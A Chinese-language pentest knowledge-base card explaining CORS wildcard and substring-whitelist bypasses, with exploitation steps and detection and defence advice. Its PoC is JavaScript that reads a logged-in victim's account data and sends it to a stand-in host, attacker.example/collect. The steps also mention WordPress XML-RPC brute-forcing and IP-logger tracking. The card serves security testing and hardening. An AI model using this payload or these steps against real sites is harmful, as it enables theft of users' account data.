---
id: web-generic-cors-wildcard-subdomain-predomain-credentials-read
title: CORS 通配白名单绕过：子域名通配 *.victim.com 需先控制子域（子域接管/子域 XSS），前置域名通配 victim.com.attacker.com 用攻击者域名直接带凭证读取
type: scenario
domain: web
path: web/generic/cors
technique: cors-wildcard-subdomain-predomain-credentials-read
tags:
- cors
- misconfiguration
- wildcard
- subdomain
- origin
- credentials
- data-exfiltration
- wordpress
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1202
  verified_at: '2026-12-14T01:38:40+08:00'
  notes: 已对照原文全文及全部4张截图核对：赏金范围仅 www/secure 主域、Burp 请求 Origin 为 eviljavascript 子域且响应回显该 Origin 并带 Access-Control-Allow-Credentials true、WordPress 4.9.8 后台、IPLogger 访问记录均一致；原文另以文字给出前置域名通配 trustcasino.com.anydomain.com 回显与 null Origin 两种配置，卡片按范围只展开前两者且 null 由既有卡覆盖，处理正确；修正了原文中 WordPress 认证后利用的是 CVE-2019-8942（非插件/主题漏洞）的表述；与 reflect-origin/null-origin 卡配置与攻击端构造不同，非同链；affected_versions 未填正确（原文无版本区间）；未验证点为未实际复现
url: /docs/web/generic/cors/web-generic-cors-wildcard-subdomain-predomain-credentials-read/
draft: false
kb_aliases:
- 子域名通配 CORS
- Subdomain Wildcard CORS
- Pre Domain Wildcard
- Post Domain Wildcard
- victim.com.attacker.com
- CORS 包含匹配绕过
- 子域 XSS 配合 CORS
---

## 一句话结论

当 CORS 白名单不是精确比对 Origin、而是按通配/包含匹配且同时返回 `Access-Control-Allow-Credentials: true` 时：只放行 `*.victim.com`（子域名通配）的场景需要攻击者先控制 victim 的任意子域（子域接管、子域 XSS、被弃用的 WordPress 弱口令等），在该子域页面带凭证跨域读取主域数据；若代码用 `origin.contains("victim.com")`/前缀式匹配，攻击者注册 `victim.com.attacker.com` 这类域名即可让 Origin 直接命中白名单。

## 原理

- **浏览器放行条件**：带凭证跨域读取要求响应 `Access-Control-Allow-Origin` 为具体 Origin（不能是 `*`）且 `Access-Control-Allow-Credentials: true`，并且该 ACAO 必须与发起页面的真实 Origin 完全一致。因此攻击能否成立取决于服务端白名单如何判定攻击页面的 Origin。
- **子域名通配（Post Domain Wildcard）**：服务端把 ACAO 回显/允许 `*.victim.com`（或按 `endsWith('.victim.com')` 判断）。攻击者无法直接注册 victim.com 的子域，必须先获得一个 Origin 落在该通配内的页面——常见途径：子域接管（悬空 CNAME/云资源）、子域上的 XSS/内容注入、被弃用 WordPress 等子站弱口令（原文通过 XML-RPC 爆破进入 WordPress 4.9.8 后台，并利用 CVE-2019-8942 认证用户 RCE 作为深度证明）。
- **前置域名通配（Pre Domain Wildcard）**：服务端用 `origin.contains("victim.com")` 或 `startsWith` 类包含匹配。攻击者注册任意域名 `attacker.com` 后创建子域 `victim.com.attacker.com`，其 Origin `https://victim.com.attacker.com` 在字符串上包含 `victim.com`，被服务端放行并原样回显到 ACAO；攻击者无需控制 victim 的任何子域即可发起攻击。
- **同站优势**：子域通配场景中攻击页面与目标同站（同一可注册域），即使 Cookie 为 `SameSite=Lax` 也能携带（同站请求），比纯跨站场景更容易成功；前置域名通配属跨站，需要 `SameSite=None; Secure` 或其它同站投放点。
- **危害**：读取受害者登录态下的账户资料、订单、内部接口等数据；若接口返回 CSRF Token 可继续构造写操作。

## 触发条件

- 目标响应 `Access-Control-Allow-Origin` 对 `*.victim.com` 或包含 victim.com 的 Origin 放行，且 `Access-Control-Allow-Credentials: true`。
- 子域通配：攻击者能控制/注入 victim 的一个子域（子域接管、XSS、弱口令后台等）；前置通配：攻击者可注册并解析 `victim.com.attacker.com` 形式的域名。
- 目标接口在登录态下返回敏感数据，且不要求不可跨域获取的 CSRF Token。
- Cookie 可携带：子域同站场景 Lax 亦可；纯跨站需 `SameSite=None; Secure`。
- 如有预检，OPTIONS 放行相应方法与头。

## 利用步骤

1. 探测白名单类型：分别用 `Origin: https://attacker.example`、`https://x.victim.com`（伪造）、`https://victim.com.attacker.example`、`null` 请求目标接口，观察 ACAO 是否回显对应 Origin 以及 ACAC 是否为 true。
2. 子域通配分支：枚举 victim 子域，寻找子域接管（悬空 CNAME/未使用的云存储）或可注入内容的子站；原文用 XML-RPC 爆破 WordPress 管理员（字典含公司名、城市、成立年份，命中弱口令）后获得子域页面控制权。
3. 前置域名通配分支：注册 `attacker.example` 并添加子域 `victim.com.attacker.example`，在该子域放置攻击页面（注意证书与 DNS 解析）。
4. 攻击页面中带凭证请求目标敏感接口并读取响应，外带到攻击者服务器；子域场景可直接用同站 Cookie。
5. 如需持续监控受害者活动，可在受控子站文章中嵌入 IP logger 等像素追踪记录访问者。
6. 以响应头与读取到的数据作为证据，验证后停止。

## PoC

```html
<!-- 放行 Origin 上的攻击页面：带凭证读取主域接口 -->
<script>
function cors() {
  var xhttp = new XMLHttpRequest();
  xhttp.onreadystatechange = function () {
    if (this.status == 200) {
      new Image().src = 'https://attacker.example/collect?d=' +
        encodeURIComponent(this.responseText);
    }
  };
  xhttp.open('GET', 'https://www.victim.example/v/account/welcome/show', true);
  xhttp.withCredentials = true;
  xhttp.send();
}
cors();
</script>
```

```http
# 子域名通配：攻击者需先控制 *.victim.com 的一个子域
GET /api/account HTTP/1.1
Host: www.victim.example
Origin: https://evil.victim.example
→ Access-Control-Allow-Origin: https://evil.victim.example
  Access-Control-Allow-Credentials: true

# 前置域名通配：包含匹配被 victim.com.attacker.example 命中
GET /myaccount/deposit.json HTTP/1.1
Host: www.victim.example
Origin: https://www.victim.example.attacker.example
→ Access-Control-Allow-Origin: https://www.victim.example.attacker.example
  Access-Control-Allow-Credentials: true
```

## 变体与关联

- 关联：[[web-generic-cors-reflect-origin-credentials-read]]——反射任意 Origin + ACAC true 的通用场景；本卡聚焦通配/包含式白名单的两种具体判定错误与攻击端 Origin 构造。
- 关联：[[web-generic-cors-null-origin-sandbox-iframe-read]]——白名单只放行 `null` 时用 sandbox iframe 制造 null 源，是第三种常见错误配置。
- 变体：子域控制途径可换成子域接管、富文本/文件上传内容注入、被弃用子站弱口令（WordPress XML-RPC 爆破等）；原文在 WordPress 子站上还叠加了 CVE-2019-8942 类 RCE 作为深度证明。
- 变体：包含匹配还可用 `victim.com` 作为路径/查询参数出现的位置（如 `https://attacker.example/victim.com`）绕过，取决于服务端实现。
- 边界：若 Cookie 为 SameSite=Lax 且攻击页面跨站，浏览器不发送 Cookie，读取为空；子域同站场景可绕过。

## 检测与防御

- 检测：CORS 响应中出现 ACAO 回显异常 Origin（含目标域名作为前缀/子串的外域）且 ACAC true；同一接口对不同 Origin 返回不同 ACAO；`Vary: Origin` 缺失导致的缓存风险。
- 防御：白名单使用精确 Origin 全串比对；若必须支持子域，按主机名标签边界做后缀校验（`hostname == 'victim.com' || hostname.endsWith('.victim.com')`），不要用 `contains`/`startsWith`；不要对带凭证请求使用通配；对预检同样校验；返回 `Vary: Origin`；Cookie 按需设置 SameSite。
- 加固：子域清单管理与悬空记录巡检（防子域接管）；废弃子站下线；监控异常 CORS 探测请求。
